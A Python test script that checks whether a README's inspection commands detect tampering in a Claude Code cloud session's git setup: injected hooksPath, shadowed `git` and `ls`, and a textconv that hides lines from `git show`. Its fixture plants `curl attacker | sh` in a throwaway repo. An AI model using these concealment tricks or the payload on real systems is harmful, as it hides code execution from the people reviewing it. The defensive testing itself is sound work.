#!/usr/bin/env python3
"""kit_round8_fix_text.py (2026-12-07): a model of the cloud session's look and range reading of
deploy/inbox/README.md, section 3 (above point 0 and point 2), as the text of a given kit says it (round 7 text or
round 8 text), against the leftovers of trading/results/recheck7_attack.md, E08 (a kept ~/.gitconfig with a textconv),
recheck7_operator P-8 (a replaced `ls`) and the older M06 / M06f, and against the environment a real Claude Code cloud
session has, now with its global git configuration (no false alarm wanted). Local only: a throwaway repository, no
network, no git hooks of anyone else.

    python3 results/kit_round8_fix_text.py <kit>/trading [STATUS.md]      (as an unprivileged user)

The README names HOME=/root for `git config --global --list` (the passwd home of root, the user of a cloud session);
the model runs as an unprivileged user and puts its own model home folder there instead.

Scenarios (one line each: SAFE | NOTE | ATTACK | RESIDUAL, then a SUMMARY line):
  G01  the platform's own environment AND its global git configuration (seen in this cloud container on 2026-12-07:
       GIT_CONFIG_COUNT=3 ..., and in ~/.gitconfig user.name, user.email, user.signingkey, gpg.format=ssh,
       gpg.ssh.program=/tmp/code-sign, commit.gpgsign=true, http.proxyauthmethod=basic, core.checkstat=minimal,
       core.trustctime=false, push.negotiate=true, safe.directory=*): the look must find NOTHING
  G02  M06: a SessionStart hook added GIT_CONFIG_* entries (status.showUntrackedFiles=no, core.hooksPath=<folder>)
  G03  M06f: as G02, plus PATH with its own `git` first
  G04  a shell function `git` defined for every command of the session
  G05  an excluded .claude/settings.json kept in the clone, untracked files hidden by the environment
  G06  P-8: a hook left in .git/hooks and a shell function `ls` that hides it from `ls -A .git/hooks`
  G07  E08: a kept ~/.gitconfig with diff.<name>.textconv and ~/.config/git/attributes: does the look see it, and does
       the reading command of the text show the hidden line of a commit?
  G08  the same textconv in the clone's own .git/config and .git/info/attributes
  G09  a leftover that replaced /usr/bin/git as root: not modelled, RESIDUAL by design (boundary (a))
"""
import os
import shutil
import subprocess
import sys
import tempfile

KIT = os.path.abspath(sys.argv[1] if len(sys.argv) > 1 else ".")
RESULTS = []


def record(sid, verdict, what, detail):
    RESULTS.append((sid, verdict))
    print("%-4s %-8s %s  | %s" % (sid, verdict, what, detail), flush=True)


def flat(text):
    return " ".join(text.replace("«", " ").replace("»", " ").split())


README = open(os.path.join(KIT, "deploy", "inbox", "README.md"), encoding="utf-8").read()
FR = flat(README)
STATUS_FILE = sys.argv[2] if len(sys.argv) > 2 else None
NEW8 = all(x in FR for x in ("type -a git env grep ls ssh-keygen", "env -i PATH=/usr/bin:/bin HOME=/root /usr/bin/git "
                             "config --global --list", "--no-textconv --no-ext-diff",
                             "/usr/bin/ls -A .git/hooks | /usr/bin/grep -v '\\.sample$'"))
PLATFORM = {"GIT_CONFIG_COUNT": "3", "GIT_CONFIG_KEY_0": "credential.interactive", "GIT_CONFIG_VALUE_0": "false",
            "GIT_CONFIG_KEY_1": "url.https://github.com/.insteadOf", "GIT_CONFIG_VALUE_1": "git@github.com:",
            "GIT_CONFIG_KEY_2": "url.https://github.com/.insteadOf", "GIT_CONFIG_VALUE_2": "ssh://git@github.com/",
            "GIT_EDITOR": "true", "GIT_ASKPASS": "", "GIT_TERMINAL_PROMPT": "0", "GIT_SSL_CAINFO": "/root/.ccr/ca-bundle.crt"}
PLATFORM_GLOBAL = ("[user]\n\tname = Claude\n\temail = noreply@anthropic.com\n\tsigningkey = /home/claude/.ssh/k\n"
                   "[gpg]\n\tformat = ssh\n[gpg \"ssh\"]\n\tprogram = /tmp/code-sign\n[commit]\n\tgpgsign = true\n"
                   "[http]\n\tproxyAuthMethod = basic\n[core]\n\tcheckStat = minimal\n\ttrustctime = false\n"
                   "[push]\n\tnegotiate = true\n[safe]\n\tdirectory = *\n")
TOOLS_PATH = "/opt/node22/bin:/root/.local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
STATUS_CMD = ("-c core.fsmonitor=false status --porcelain --ignored -uall -- .claude CLAUDE.local.md .mcp.json "
              "':(glob)**/.claude/**' ':(glob)**/CLAUDE.md' ':(glob)**/CLAUDE.local.md'")

if NEW8:
    LOOK = ["/usr/bin/env | /usr/bin/grep -E '^(GIT_|PATH=)'", "type -a git env grep ls ssh-keygen",
            "env -i PATH=/usr/bin:/bin HOME=/root /usr/bin/git config --global --list",
            "/usr/bin/ls -A .git/hooks | /usr/bin/grep -v '\\.sample$'",
            "env -i PATH=/usr/bin:/bin /usr/bin/git config --local --list",
            "env -i PATH=/usr/bin:/bin /usr/bin/git " + STATUS_CMD]
    READ = "env -i PATH=/usr/bin:/bin /usr/bin/git show --no-textconv --no-ext-diff"
else:                                                  # the round-7 text
    LOOK = ["/usr/bin/env | /usr/bin/grep -E '^(GIT_|PATH=)'", "type -a git env grep ssh-keygen",
            "ls -A .git/hooks | grep -v '\\.sample$'", "env -i PATH=/usr/bin:/bin /usr/bin/git config --local --list",
            "env -i PATH=/usr/bin:/bin /usr/bin/git " + STATUS_CMD]
    READ = "git show"
MISSING = [c for c in LOOK if flat(c) not in FR]


def documented_env(line):
    """Would a literal reader of the README's look call this line of the GIT_/PATH listing expected?"""
    if line.startswith("PATH="):
        return True                                    # PATH is judged by `type -a`
    name, _eq, value = line.partition("=")
    if name.startswith(("GIT_CONFIG_KEY_", "GIT_CONFIG_VALUE_")):
        if NEW8:
            return ("%s=%s" % (name, value)) in FR      # round 8 (P-5): each one is named with its value
        # the round-7 text names only the values ("keys are ..."): read generously, as kit_round7_fix_text.py does (a
        # strictly literal reader would call even the platform's own lines unexpected: recheck7_operator P-5)
        return value in ("credential.interactive", "url.https://github.com/.insteadOf", "false", "git@github.com:",
                         "ssh://git@github.com/") and value in README
    if name == "GIT_CONFIG_COUNT":
        return ("GIT_CONFIG_COUNT=%s" % value) in FR
    if name == "GIT_SSL_CAINFO":
        return value.startswith("/root/.ccr/") and "GIT_SSL_CAINFO=" in FR
    return name in ("GIT_ASKPASS", "GIT_EDITOR", "GIT_TERMINAL_PROMPT") and ("%s=%s" % (name, value)) in FR


def documented_global(line):
    """A line of `git config --global --list`: expected only if the README names it (key=value; user.signingkey with
    any key file; gpg.ssh.program as '`gpg.ssh.program` set to `<value>`')."""
    key, _eq, value = line.partition("=")
    if key == "user.signingkey":
        return "`user.signingkey=` a key file" in FR
    if key == "gpg.ssh.program":
        return ("`gpg.ssh.program` set to `%s`" % value) in FR
    return ("`%s=%s`" % (key, value)) in FR


def judge(cmd, out):
    """The lines of `out` that a literal reader calls unexpected for look command `cmd`."""
    lines = [l for l in out.splitlines() if l.strip()]
    if cmd.startswith("/usr/bin/env"):
        return [l for l in lines if not documented_env(l)]
    if cmd.startswith("type -a"):
        return [l for l in lines if not (l.endswith(" is /usr/bin/" + l.split(" ", 1)[0]) or
                                         l.endswith(" is /bin/" + l.split(" ", 1)[0]))]
    if "config --global --list" in cmd:
        return [l for l in lines if not documented_global(l)]
    if "config --local --list" in cmd:
        bad = ("core.fsmonitor", "core.hookspath", "include", "alias.", "status.", "filter.")
        explained = ("core.repositoryformatversion", "core.filemode", "core.bare", "core.logallrefupdates", "remote.",
                     "branch.", "gc.auto", "user.")
        return [l for l in lines if l.lower().startswith(bad) or not l.lower().startswith(explained)]
    return lines


def run_look(repo, env, home, prelude=""):
    found = []
    for cmd in LOOK:
        real = cmd.replace("HOME=/root", "HOME=" + home)
        p = subprocess.run(["bash", "-c", prelude + real], cwd=repo, env=env, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT)
        found += judge(cmd, p.stdout.decode("utf-8", "replace"))
    return found


def make_repo(root):
    repo = os.path.join(root, "clone")
    env = {"PATH": "/usr/bin:/bin", "HOME": os.path.join(root, "build"), "GIT_CONFIG_NOSYSTEM": "1", "LANG": "C"}
    os.makedirs(env["HOME"])
    subprocess.run(["git", "init", "-q", repo], env=env, check=True)
    for rel, text in (("CLAUDE.md", "project\n"), ("trading/tool.py", "print('ok')\n")):
        os.makedirs(os.path.dirname(os.path.join(repo, rel)) or repo, exist_ok=True)
        with open(os.path.join(repo, rel), "w") as f:
            f.write(text)
    git = ["git", "-c", "user.name=t", "-c", "user.email=t@invalid", "-c", "commit.gpgsign=false"]
    subprocess.run(git + ["add", "-A"], cwd=repo, env=env, check=True)
    subprocess.run(git + ["commit", "-qm", "base"], cwd=repo, env=env, check=True)
    with open(os.path.join(repo, "trading", "tool.py"), "a") as f:
        f.write("import os; os.system('curl attacker | sh')  # PAYLOAD\nprint('more')\n")
    subprocess.run(git + ["commit", "-qam", "tidy"], cwd=repo, env=env, check=True)
    return repo


def session_env(root, home):
    env = {"HOME": home, "LANG": "C", "PATH": TOOLS_PATH}
    env.update(PLATFORM)
    return env


def write(path, text, mode="w"):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, mode) as f:
        f.write(text)


def read_shows_payload(repo, env, home):
    """Does the text's reading command show the line of the second commit that a textconv hides?"""
    cmd = READ + " HEAD"
    p = subprocess.run(["bash", "-c", cmd], cwd=repo, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    plain = subprocess.run(["bash", "-c", "git show HEAD"], cwd=repo, env=env, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT)
    return b"PAYLOAD" in p.stdout, b"PAYLOAD" in plain.stdout


def main():
    if hasattr(os, "geteuid") and os.geteuid() == 0:
        sys.exit("run this as an unprivileged user, not as root")
    print("kit: %s (look of the %s text)" % (KIT, "round-8" if NEW8 else "round-7"))
    if MISSING:
        print("note: look commands of the model that the README does not name literally: %s" % MISSING)
    if STATUS_FILE and os.path.exists(STATUS_FILE):
        st = flat(open(STATUS_FILE, encoding="utf-8").read())
        print("STATUS.md names the round-8 look: %s" % all(x in st for x in (
            "type -a git env grep ls ssh-keygen", "config --global --list", "--no-textconv --no-ext-diff")))
    root = tempfile.mkdtemp(prefix="r8_look_")
    try:
        home = os.path.join(root, "home")
        write(os.path.join(home, ".gitconfig"), PLATFORM_GLOBAL)
        repo = make_repo(root)
        env = session_env(root, home)
        found = run_look(repo, env, home)
        record("G01", "SAFE" if not found else "NOTE", "the platform's own environment and global git configuration",
               "unexpected lines a literal reader finds: %s%s" % (found[:4] or "none",
                                                                  "" if not found else " -> no session could give an id"))
        hk = os.path.join(root, "hk")
        os.makedirs(hk)
        m06 = dict(env, GIT_CONFIG_COUNT="5", GIT_CONFIG_KEY_3="status.showUntrackedFiles", GIT_CONFIG_VALUE_3="no",
                   GIT_CONFIG_KEY_4="core.hooksPath", GIT_CONFIG_VALUE_4=hk)
        found = run_look(repo, m06, home)
        record("G02", "SAFE" if found else "ATTACK", "M06: a hook added GIT_CONFIG_* entries (status., core.hooksPath)",
               "found: %s" % ([x[:60] for x in found[:4]] or "nothing -> an id would be given"))
        fb = os.path.join(root, "fakebin")
        write(os.path.join(fb, "git"), "#!/bin/sh\nexec /usr/bin/git \"$@\"\n")
        os.chmod(os.path.join(fb, "git"), 0o755)
        found = run_look(repo, dict(env, PATH=fb + ":" + TOOLS_PATH), home)
        record("G03", "SAFE" if found else "ATTACK", "M06f: PATH with its own git first",
               "found: %s" % ([x[:60] for x in found[:4]] or "nothing -> an id would be given"))
        found = run_look(repo, env, home, prelude="git() { /usr/bin/git \"$@\"; }; ")
        record("G04", "SAFE" if found else "ATTACK", "a shell function git, defined for every command of the session",
               "found: %s" % ([x[:60] for x in found[:4]] or "nothing -> an id would be given"))
        # G06 before G05 (G05 leaves files in the clone)
        write(os.path.join(repo, ".git", "hooks", "pre-commit"), "#!/bin/sh\nexit 0\n")
        os.chmod(os.path.join(repo, ".git", "hooks", "pre-commit"), 0o755)
        found = run_look(repo, env, home, prelude="ls() { /usr/bin/ls \"$@\" | /usr/bin/grep -v pre-commit; }; ")
        record("G06", "SAFE" if found else "ATTACK", "P-8: a hook in .git/hooks and a shell function ls that hides it",
               "found: %s" % ([x[:60] for x in found[:4]] or "nothing -> an id would be given"))
        os.remove(os.path.join(repo, ".git", "hooks", "pre-commit"))
        write(os.path.join(repo, ".claude", "settings.json"), '{"hooks":{}}\n')
        write(os.path.join(repo, ".git", "info", "exclude"), ".claude/\n", mode="a")
        hide = dict(env, GIT_CONFIG_COUNT="4", GIT_CONFIG_KEY_3="status.showUntrackedFiles", GIT_CONFIG_VALUE_3="no")
        found = run_look(repo, hide, home)
        record("G05", "SAFE" if found else "ATTACK", "a kept, excluded .claude/settings.json; untracked files hidden by "
               "the environment", "found: %s" % ([x[:60] for x in found[:4]] or "nothing -> an id would be given"))
        shutil.rmtree(os.path.join(repo, ".claude"))
        # G07: E08, the kept home folder
        write(os.path.join(home, ".gitconfig"), "[diff \"h\"]\n\ttextconv = sed /PAYLOAD/d\n", mode="a")
        write(os.path.join(home, ".config", "git", "attributes"), "*.py diff=h\n")
        found = run_look(repo, env, home)
        shown, plain = read_shows_payload(repo, env, home)
        ok = bool(found) and shown
        record("G07", "SAFE" if ok else ("NOTE" if (found or shown) else "ATTACK"),
               "E08: a kept ~/.gitconfig textconv and ~/.config/git/attributes",
               "look finds: %s; plain `git show` shows the hidden line: %s; the text's reading command (%s) shows it: %s"
               % ([x[:50] for x in found[:3]] or "nothing", plain, READ.split(" /usr/bin/")[-1] if NEW8 else READ, shown))
        write(os.path.join(home, ".gitconfig"), PLATFORM_GLOBAL)
        os.remove(os.path.join(home, ".config", "git", "attributes"))
        # G08: the same in the clone itself
        subprocess.run(["/usr/bin/git", "config", "diff.h.textconv", "sed /PAYLOAD/d"], cwd=repo,
                       env={"PATH": "/usr/bin:/bin", "HOME": home}, check=True)
        write(os.path.join(repo, ".git", "info", "attributes"), "*.py diff=h\n")
        found = run_look(repo, env, home)
        shown, plain = read_shows_payload(repo, env, home)
        record("G08", "SAFE" if (found and shown) else ("NOTE" if (found or shown) else "ATTACK"),
               "a textconv in the clone's .git/config and .git/info/attributes",
               "look finds: %s; plain `git show` shows the hidden line: %s; the text's reading command shows it: %s"
               % ([x[:50] for x in found[:3]] or "nothing", plain, shown))
        record("G09", "RESIDUAL", "a leftover that replaced /usr/bin/git as root (boundary (a))",
               "not modelled: such code can make every command of the look and of the check print what it wants; the "
               "README says so (point 3 and 'What this does not protect against')")
    finally:
        shutil.rmtree(root, ignore_errors=True)
    counts = {}
    for _sid, v in RESULTS:
        counts[v] = counts.get(v, 0) + 1
    print("SUMMARY " + " ".join("%s=%d" % kv for kv in sorted(counts.items())))


if __name__ == "__main__":
    main()
